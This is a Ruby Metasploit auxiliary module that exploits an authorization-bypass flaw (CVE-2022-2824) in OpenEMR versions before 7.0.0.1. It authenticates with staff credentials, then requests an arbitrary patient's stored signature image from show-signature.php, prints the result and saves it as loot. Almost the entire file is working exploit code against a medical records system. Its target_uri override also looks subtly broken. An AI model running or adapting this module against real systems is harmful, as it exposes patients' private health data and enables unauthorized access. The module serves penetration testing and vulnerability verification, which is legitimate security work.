class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.0.1 Authenticated Authorization Bypass Signature Disclosure',
        'Description' => %q{
          This module exploits an authorization bypass vulnerability (IDOR, CWE-639)
          in portal/sign/lib/show-signature.php in OpenEMR prior to 7.0.0.1
          (CVE-2022-2824). The endpoint reads a JSON request body and, on the staff
          code path, validates the supplied 'user' against the session's authUserID
          but performs no authorization check on the 'pid' (patient id). An
          authenticated staff user can therefore supply an arbitrary pid and read
          the onsite_signatures sig_image stored for that patient.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2022-2824']
        ],
        'DisclosureDate' => 'Aug 15, 2022',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default']),
        OptInt.new('TARGET_PID', [true, 'Target patient ID to read signature for', 1]),
        OptInt.new('USER_ID', [true, 'Authenticated user ID (authUserID)', 1])
      ]
    )
  end

  def run
    print_status('Attempting to authenticate to OpenEMR...')

    login_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => login_uri,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response received from target during authentication')
      return
    end

    if res.body.include?('login_screen.php')
      print_error('Authentication failed - redirected to login screen')
      return
    end

    if res.code == 302 && res.headers['Location'].to_s.include?('login_screen.php')
      print_error('Authentication failed - redirected to login screen')
      return
    end

    cookies = res.get_cookies
    if cookies.nil? || cookies.empty?
      print_error('No session cookie received after authentication')
      return
    end

    print_good('Authentication successful, session cookie obtained')

    print_status("Attempting to read signature for patient ID: #{datastore['TARGET_PID']}")

    vuln_uri = normalize_uri(target_uri.path, 'portal', 'sign', 'lib', 'show-signature.php')

    json_body = {
      'pid' => datastore['TARGET_PID'],
      'user' => datastore['USER_ID'],
      'type' => 'patient-signature',
      'is_portal' => false
    }.to_json

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => vuln_uri,
      'cookie' => cookies,
      'ctype' => 'application/json',
      'data' => json_body
    )

    unless res
      print_error('No response received from target during exploitation')
      return
    end

    if res.body.include?('"error"')
      print_error("Exploitation failed - error in response: #{res.body}")
      return
    end

    if res.body.include?('error not an admin')
      print_error('Exploitation failed - access denied')
      return
    end

    if res.code == 200 && !res.body.empty?
      print_good('File content:')
      print_line(res.body)

      loot_path = store_loot(
        'openemr.signature',
        'application/octet-stream',
        datastore['RHOST'],
        res.body,
        "patient_#{datastore['TARGET_PID']}_signature.txt",
        'OpenEMR Patient Signature Data'
      )
      print_good("Signature data saved to: #{loot_path}")

      report_vuln(
        host: datastore['RHOST'],
        port: datastore['RPORT'],
        name: name,
        refs: references,
        info: "Successfully retrieved signature for patient ID #{datastore['TARGET_PID']}"
      )
    else
      print_error("Unexpected response - HTTP code: #{res.code}")
      return
    end
  end

  def target_uri
    datastore['TARGETURI']
  end
end